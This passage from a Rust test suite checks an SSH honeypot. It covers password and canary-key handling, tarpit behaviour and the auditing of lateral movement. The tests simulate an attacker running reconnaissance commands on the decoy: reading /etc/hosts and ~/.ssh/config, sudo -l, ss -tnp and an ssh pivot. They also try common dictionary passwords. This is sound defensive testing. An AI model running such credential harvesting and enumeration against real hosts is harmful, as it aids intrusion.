    let closed_on_time = tokio::time::timeout(Duration::from_secs(3), async {
        while let Some(msg) = pty.wait().await {
            if matches!(msg, ChannelMsg::Close) {
                break;
            }
        }
    })
    .await;
    assert!(
        closed_on_time.is_ok(),
        "SSH session socket must close promptly when max_session_duration_secs expires"
    );

    let _ = tx_short.send(true);
    tokio::time::timeout(Duration::from_secs(2), task_short)
        .await
        .expect("short server shutdown timeout")
        .expect("join short")
        .expect("short ok");
}

#[tokio::test]
async fn test_real_ssh_concurrent_same_ip_sessions_serialize_vfs_without_clobber() {
    let dir = tempfile::tempdir().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("haldir.db")).expect("open sqlite");
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("host_key").to_string_lossy().into_owned();
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];

    let mut cfg = SshServerConfig::new(policy);
    cfg.auth_rejection_delay = Duration::from_millis(5);
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: Some(store.clone()),
            llm: None,
            node_secret: [0x71u8; 32],
        },
    )
    .expect("bind ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    let mut s1 = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect s1");
    let mut s2 = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect s2");
    assert!(s1.authenticate_password("deploy", "pw").await.expect("a1").success());
    assert!(s2.authenticate_password("deploy", "pw").await.expect("a2").success());

    let (r1, r2) = tokio::join!(
        exec_cmd(&mut s1, "echo alpha > /tmp/concurrent_a"),
        exec_cmd(&mut s2, "echo beta > /tmp/concurrent_b"),
    );
    assert_eq!(r1.2, Some(0), "s1 stderr={}", r1.1);
    assert_eq!(r2.2, Some(0), "s2 stderr={}", r2.1);

    let (out_a, _, code_a) = exec_cmd(&mut s1, "cat /tmp/concurrent_a").await;
    let (out_b, _, code_b) = exec_cmd(&mut s1, "cat /tmp/concurrent_b").await;
    assert_eq!(code_a, Some(0));
    assert_eq!(code_b, Some(0));
    assert_eq!(out_a, "alpha\n");
    assert_eq!(out_b, "beta\n");

    let _ = s1.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = s2.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx.send(true);
    task.await.expect("join ssh").expect("ssh ok");
    store.close_async().await.expect("close sqlite");
}

#[tokio::test]
async fn test_real_ssh_default_config_honeypotbuster_immunity() {
    let dir = tempfile::tempdir().expect("tempdir");
    let node_secret = [0x88u8; 32];
    let defaults = derive_ssh_default_credentials(&node_secret);
    let (root_user, root_pw) = (&defaults[0].0, &defaults[0].1);
    let (svc_user, svc_pw) = (&defaults[1].0, &defaults[1].1);
    assert_eq!(root_user, "root");
    assert_ne!(svc_user, "root");
    assert_ne!(svc_user, "haldir");

    // Server A: strictly default SshConfig (accepted_credentials = [], allow_any_publickey = false,
    // reject_first_n_auth_attempts = 1).
    let mut policy_a = HaldirConfig::default();
    assert!(policy_a.ssh.accepted_credentials.is_empty());
    assert!(!policy_a.ssh.allow_any_publickey);
    assert_eq!(policy_a.ssh.reject_first_n_auth_attempts, 1);
    policy_a.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy_a.ssh.host_key_path = dir.path().join("hk_hb_a").to_string_lossy().into_owned();
    let mut cfg_a = SshServerConfig::new(policy_a);
    cfg_a.auth_rejection_delay = Duration::from_millis(5);
    let server_a = HaldirSshServer::bind(
        cfg_a,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: None,
            llm: None,
            node_secret,
        },
    )
    .expect("bind default ssh A");
    let addr_a = server_a.local_addr();
    let (tx_a, rx_a) = watch::channel(false);
    let task_a = tokio::spawn(server_a.serve(rx_a));

    // 1. All 6 common/random HoneypotBuster passwords for `root` must be rejected (0/6).
    let mut probe_sess = client::connect(client_cfg(), addr_a, NoopClient)
        .await
        .expect("connect probe");
    let probes = [
        "asdfjkl;randomgarbage",
        "password",
        "123456",
        "qwerty",
        "banana",
        "wrongpass",
    ];
    let mut accepted = 0usize;
    for pw in probes {
        if probe_sess
            .authenticate_password("root", pw)
            .await
            .expect("probe auth")
            .success()
        {
            accepted += 1;
        }
    }
    assert_eq!(accepted, 0, "default config must reject all 6 HoneypotBuster probes (0/6)");
    let _ = probe_sess.disconnect(Disconnect::ByApplication, "", "").await;

    // 2. Fresh default server B: exact node-pinned `root` password respects reject_first_n = 1,
    //    succeeds on attempt #2, while a second distinct dictionary password for `root` is STILL rejected.
    let mut policy_b = HaldirConfig::default();
    policy_b.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy_b.ssh.host_key_path = dir.path().join("hk_hb_b").to_string_lossy().into_owned();
    let mut cfg_b = SshServerConfig::new(policy_b);
    cfg_b.auth_rejection_delay = Duration::from_millis(5);
    let server_b = HaldirSshServer::bind(
        cfg_b,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: None,
            llm: None,
            node_secret,
        },
    )
    .expect("bind default ssh B");
    let addr_b = server_b.local_addr();
    let (tx_b, rx_b) = watch::channel(false);
    let task_b = tokio::spawn(server_b.serve(rx_b));

    let mut pinned_sess = client::connect(client_cfg(), addr_b, NoopClient)
        .await
        .expect("connect pinned");
    assert!(
        !pinned_sess
            .authenticate_password(root_user, root_pw)
            .await
            .expect("pinned attempt 1")
            .success(),
        "first attempt must still be rejected by reject_first_n_auth_attempts=1"
    );
    assert!(
        pinned_sess
            .authenticate_password(root_user, root_pw)
            .await
            .expect("pinned attempt 2")
            .success(),
        "exact node-pinned root password must succeed after reject_first_n_auth_attempts"
    );
    let _ = pinned_sess.disconnect(Disconnect::ByApplication, "", "").await;

    // Now past reject_first_n_auth_attempts: a second distinct dictionary password for `root`
    // and `"haldir"` username must BOTH be rejected (proving max 1 password per username).
    let second_dict_root_pw = if root_pw == "toor" { "admin123" } else { "toor" };
    let mut second_sess = client::connect(client_cfg(), addr_b, NoopClient)
        .await
        .expect("connect second");
    assert!(
        !second_sess
            .authenticate_password("root", second_dict_root_pw)
            .await
            .expect("second dict root pw")
            .success(),
        "second distinct dictionary password for root must be rejected"
    );
    assert!(
        !second_sess
            .authenticate_password("haldir", root_pw)
            .await
            .expect("haldir user rejected")
            .success(),
        "username `haldir` must never be accepted"
    );
    assert!(
        second_sess
            .authenticate_password(svc_user, svc_pw)
            .await
            .expect("pinned service user")
            .success(),
        "exact node-pinned service credential must succeed"
    );
    let _ = second_sess.disconnect(Disconnect::ByApplication, "", "").await;

    let _ = tx_a.send(true);
    let _ = tx_b.send(true);
    task_a.await.expect("join A").expect("ok A");
    task_b.await.expect("join B").expect("ok B");
}

#[tokio::test]
async fn test_real_ssh_default_config_openssh_faithful_pubkey_rejection() {
    let dir = tempfile::tempdir().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("haldir.db")).expect("open sqlite");
    let ban_table = Arc::new(BanTable::new(vec![]));

    let canary_key =
        PrivateKey::random(&mut russh::keys::key::safe_rng(), Algorithm::Ed25519).expect("keygen");
    let canary_fp = canary_key.public_key().fingerprint(HashAlg::Sha256).to_string();
    let pubkey_canary = RegisteredCanary {
        id: CanaryId([0xDE, 0xAD, 0xBE, 0xEF, 0x01, 0x02, 0x03, 0x04]),
        kind: CanaryKind::SshPubKey,
        token: canary_fp,
        secret: None,
        scope: "ssh:pubkey".to_owned(),
        revoked: false,
        created_at_ms: now_unix_ms(),
    };

    let mut policy = HaldirConfig::default();
    assert!(policy.ssh.accepted_credentials.is_empty());
    assert!(!policy.ssh.allow_any_publickey);
    // The client comes from loopback, and by default a proxy is expected there.
    policy.trusted_proxies = Vec::new();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("hk_pk").to_string_lossy().into_owned();
    let mut cfg = SshServerConfig::new(policy);
    cfg.auth_rejection_delay = Duration::from_millis(5);
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::clone(&ban_table),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![pubkey_canary],
            )),
            store: Some(store.clone()),
            llm: None,
            node_secret: [0x91u8; 32],
        },
    )
    .expect("bind default ssh pubkey");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    // 1. Three distinct arbitrary non-canary SSH public keys are ALWAYS rejected (0/3).
    let mut non_canary_sess = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect non-canary");
    let mut accepted = 0usize;
    for user in ["root", "deploy", "ubuntu"] {
        let rand_key =
            PrivateKey::random(&mut russh::keys::key::safe_rng(), Algorithm::Ed25519)
                .expect("random keygen");
        if non_canary_sess
            .authenticate_publickey(user, PrivateKeyWithHashAlg::new(Arc::new(rand_key), None))
            .await
            .expect("non-canary pubkey auth")
            .success()
        {
            accepted += 1;
        }
    }
    assert_eq!(accepted, 0, "default config must reject all arbitrary non-canary pubkeys (0/3)");
    assert_eq!(
        ban_table.check(&ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)), None, now_unix_ms()),
        BanVerdict::Allow
    );
    assert_eq!(store.count_rows_async().await.expect("counts").canary_trips, 0);
    let _ = non_canary_sess.disconnect(Disconnect::ByApplication, "", "").await;

    // 2. Registered CanaryKind::SshPubKey STILL succeeds immediately and triggers enforcement.
    let mut canary_sess = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect canary");
    let auth = canary_sess
        .authenticate_publickey(
            "root",
            PrivateKeyWithHashAlg::new(Arc::new(canary_key), None),
        )
        .await
        .expect("canary pubkey auth");
    assert!(auth.success(), "registered SSH pubkey canary must still succeed");
    assert_eq!(
        ban_table.check(&ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)), None, now_unix_ms()),
        BanVerdict::Drop
    );
    let counts = store.count_rows_async().await.expect("counts after trip");
    assert_eq!(counts.canary_trips, 1);
    assert!(counts.outbox_pending >= 1);
    let _ = canary_sess.disconnect(Disconnect::ByApplication, "", "").await;

    let _ = tx.send(true);
    task.await.expect("join").expect("ok");
    store.close_async().await.expect("close sqlite");
}

#[tokio::test]
async fn test_real_ssh_tarpit_zero_wire_fingerprint() {
    let dir = tempfile::tempdir().expect("tempdir");
    let ban_table = Arc::new(BanTable::new(vec![]));
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("hk_tp").to_string_lossy().into_owned();
    let mut cfg = SshServerConfig::new(policy);
    cfg.tarpit_interval = Duration::from_millis(10);
    cfg.tarpit_max_lines = 4;

    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp {
                ip: IpAddr::V4(Ipv4Addr::LOCALHOST),
                ttl_secs: 60,
            },
            None,
            1,
            now_unix_ms(),
            60,
        ),
        now_unix_ms(),
    );

    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table,
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: None,
            llm: None,
            node_secret: [0x92u8; 32],
        },
    )
    .expect("bind tarpit ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    let stream = TcpStream::connect(addr).await.expect("connect tarpit");
    let mut reader = BufReader::new(stream);
    let mut lines = Vec::new();
    loop {
        let mut line = String::new();
        let n = tokio::time::timeout(Duration::from_secs(2), reader.read_line(&mut line))
            .await
            .expect("tarpit read timeout")
            .expect("tarpit read");
        if n == 0 {
            break;
        }
        lines.push(line);
    }

    assert_eq!(lines.len(), 4, "expected 4 pre-banner tarpit lines");
    for line in &lines {
        assert!(line.ends_with("\r\n"), "RFC 4253 line must end in CRLF: {line:?}");
        assert!(!line.starts_with("SSH-"), "pre-banner line must never start with SSH-: {line:?}");
        let lower = line.to_ascii_lowercase();
        assert!(
            !lower.contains("haldir"),
            "SSH tarpit wire output must contain zero `haldir` fingerprint: {line:?}"
        );
    }

    let _ = tx.send(true);
    task.await.expect("join").expect("ok");
}

#[tokio::test]
async fn test_real_ssh_lateral_movement_audit_and_kill_chain_correlation() {
    let dir = tempfile::tempdir().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("haldir.db")).expect("open sqlite");
    let ban_table = Arc::new(BanTable::new(vec![]));
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("hk_lat").to_string_lossy().into_owned();
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];
    let allowed_origin = policy.http.allowed_origin.clone();

    let mut cfg = SshServerConfig::new(policy);
    cfg.auth_rejection_delay = Duration::from_millis(5);
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::clone(&ban_table),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: Some(store.clone()),
            llm: None,
            node_secret: [0x93u8; 32],
        },
    )
    .expect("bind lateral ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    let mut session = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect ssh");
    assert!(
        session
            .authenticate_password("deploy", "pw")
            .await
            .expect("auth")
            .success()
    );

    let assert_clean_passive = |label: &str, out: &str, err: &str| {
        assert!(
            !out.to_ascii_lowercase().contains("haldir")
                && !err.to_ascii_lowercase().contains("haldir"),
            "{label}: leaked brand fingerprint: stdout={out:?} stderr={err:?}"
        );
        PassiveOnlySanitizer::sanitize(out, &allowed_origin)
            .unwrap_or_else(|e| panic!("{label}: stdout failed passive sanitizer: {e}"));
        PassiveOnlySanitizer::sanitize(err, &allowed_origin)
            .unwrap_or_else(|e| panic!("{label}: stderr failed passive sanitizer: {e}"));
    };

    // 1. Enumerate internal hosts, SSH config, sudo privileges, connections, and pivot.
    let (hosts_out, hosts_err, hosts_code) = exec_cmd(&mut session, "cat /etc/hosts").await;
    assert_eq!(hosts_code, Some(0), "stderr={hosts_err}");
    let company = Company::of(&[0x93; 32]);
    let (db, app) = (&company.db, &company.app.name);
    assert!(hosts_out.contains(&format!("{} {}", db.address, company.fqdn(db))));
    assert!(hosts_out.contains(&company.fqdn(&company.vault)));
    assert_clean_passive("cat /etc/hosts", &hosts_out, &hosts_err);

    let (cfg_out, cfg_err, cfg_code) =
        exec_cmd(&mut session, "cat /home/deploy/.ssh/config").await;
    assert_eq!(cfg_code, Some(0), "stderr={cfg_err}");
    assert!(cfg_out.contains(&format!("Host {}\n", db.name)));
    assert!(cfg_out.contains("IdentityFile /home/deploy/.ssh/"));
    let db_user = cfg_out.lines().find_map(|line| line.trim().strip_prefix("User ")).expect("a user");
    assert_clean_passive("cat ~/.ssh/config", &cfg_out, &cfg_err);

    let (sudo_out, sudo_err, sudo_code) = exec_cmd(&mut session, "sudo -l").await;
    assert_eq!(sudo_code, Some(0), "stderr={sudo_err}");
    assert!(sudo_out.contains(&format!("User deploy may run the following commands on {app}")));
    assert!(sudo_out.contains("NOPASSWD: /usr/bin/systemctl "));
    assert_clean_passive("sudo -l", &sudo_out, &sudo_err);

    let (ss_out, ss_err, ss_code) = exec_cmd(&mut session, "ss -tnp").await;
    assert_eq!(ss_code, Some(0), "stderr={ss_err}");
    for (machine, port) in [(db, 5_432), (&company.cache, 6_379), (&company.vault, 8_200)] {
        assert!(ss_out.contains(&format!("{}:{port}", machine.address)), "{ss_out}");
    }
    assert_clean_passive("ss -tnp", &ss_out, &ss_err);

    let (ssh_out, ssh_err, ssh_code) = exec_cmd(&mut session, &format!("ssh {}", db.name)).await;
    assert_eq!(ssh_code, Some(255));
    assert!(ssh_out.is_empty());
    assert!(ssh_err.contains(&format!("{db_user}@{}: Permission denied", db.address)));
    assert_clean_passive("ssh to the database", &ssh_out, &ssh_err);

    // 2. Interactive SSH session MUST stay alive (no disconnect or ban) so attacker keeps playing.
    let (who_out, who_err, who_code) = exec_cmd(&mut session, "whoami").await;
    assert_eq!(who_code, Some(0), "stderr={who_err}");
    assert_eq!(who_out, "deploy\n");

    let mut pty = session.channel_open_session().await.expect("open pty");
    pty.request_pty(true, "xterm", 80, 24, 0, 0, &[])
        .await
        .expect("pty req");
    pty.request_shell(true).await.expect("shell req");
    pty.data(&b"pwd\r"[..]).await.expect("send pwd");
    pty.data(&b"exit\r"[..]).await.expect("send exit");
    let mut pty_buf = Vec::new();
    while let Some(msg) = pty.wait().await {
        match msg {
            ChannelMsg::Data { data } => pty_buf.extend_from_slice(&data),
            ChannelMsg::Close => break,
            _ => {}
        }
    }
    let pty_text = String::from_utf8_lossy(&pty_buf);
    assert!(pty_text.contains("/home/deploy"), "interactive PTY must remain alive: {pty_text:?}");
    assert!(!pty_text.to_ascii_lowercase().contains("haldir"));

    let localhost_actor = ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST));
    assert_eq!(ban_table.check(&localhost_actor, None, now_unix_ms()), BanVerdict::Allow);
    assert_eq!(store.count_rows_async().await.expect("counts").outbox_pending, 0);

    // 3. SQLite WAL contains durable `lateral_movement:*` audit rows classified into
    //    (KillChainLayer::SshHoneypot, KillChainStage::LateralMovement) by the correlator.
    let audits = store
        .list_audit_events_async(100)
        .await
        .expect("list_audit_events");
    let lateral_audits: Vec<&AuditRecord> = audits
        .iter()
        .filter(|ev| ev.reason.starts_with("lateral_movement:"))
        .collect();
    assert_eq!(
        lateral_audits.len(),
        4,
        "expected 4 lateral_movement records (hosts, ssh/config, sudo, ssh), got: {lateral_audits:?}"
    );
    let reasons: Vec<&str> = lateral_audits.iter().map(|ev| ev.reason.as_str()).collect();
    assert_eq!(
        reasons,
        vec![
            "lateral_movement:credential_harvest",
            "lateral_movement:credential_harvest",
            "lateral_movement:sudo_enum",
            "lateral_movement:ssh_pivot",
        ]
    );
    for ev in &lateral_audits {
        assert_eq!(ev.actor, localhost_actor);
        assert_eq!(ev.decision, "lateral_movement");
        assert_eq!(ev.containment, ContainmentState::DecoyStateful);
        assert_eq!(ev.canary_id, None);
        assert_eq!(ev.canary_kind, None);
        assert_eq!(
            classify_audit_event(ev),
            (KillChainLayer::SshHoneypot, KillChainStage::LateralMovement)
        );
    }

    // Correlating these durable SQLite SSH records with an earlier HTTP internal-API decoy hit
    // from the same actor IP links them into a multi-layer campaign with SshHoneypot/LateralMovement.
    let mut combined = vec![AuditRecord {
        timestamp_ms: now_unix_ms().saturating_sub(1_000),
        actor: localhost_actor.clone(),
        actor_class: ActorClass::Unknown,
        containment: ContainmentState::Monitored,
        offense_count: 0,
        canary_id: None,
        canary_kind: None,
        action: Some(EnforcementAction::AuditOnly {
            reason: "internal_api:/internal/config".to_owned(),
        }),
        decision: "internal_api_decoy".to_owned(),
        shadow_mode: false,
        reason: "internal_api:/internal/config".to_owned(),
    }];
    combined.extend(audits.clone());
    // An unrelated IP's SSH lateral event must NOT be merged with localhost.
    combined.push(AuditRecord {
        timestamp_ms: now_unix_ms(),
        actor: ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 99))),
        actor_class: ActorClass::Unknown,
        containment: ContainmentState::DecoyStateful,
        offense_count: 0,
        canary_id: None,
        canary_kind: None,
        action: None,
        decision: "lateral_movement".to_owned(),
        shadow_mode: false,
        reason: "lateral_movement:ssh_pivot".to_owned(),
    });
    let campaigns = correlate_audit_records(&combined);
    assert_eq!(campaigns.len(), 1, "expected 1 multi-layer campaign: {campaigns:?}");
    let campaign = &campaigns[0];
    assert_eq!(campaign.actor_ips, vec!["127.0.0.1".to_owned()]);
    assert!(campaign.layers.contains(&KillChainLayer::InternalApiDecoy));
    assert!(campaign.layers.contains(&KillChainLayer::SshHoneypot));
    assert!(campaign.stages.contains(&KillChainStage::LateralMovement));
    assert_eq!(campaign.event_count, 5);

    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx.send(true);
    task.await.expect("join").expect("ok");
    store.close_async().await.expect("close sqlite");
}
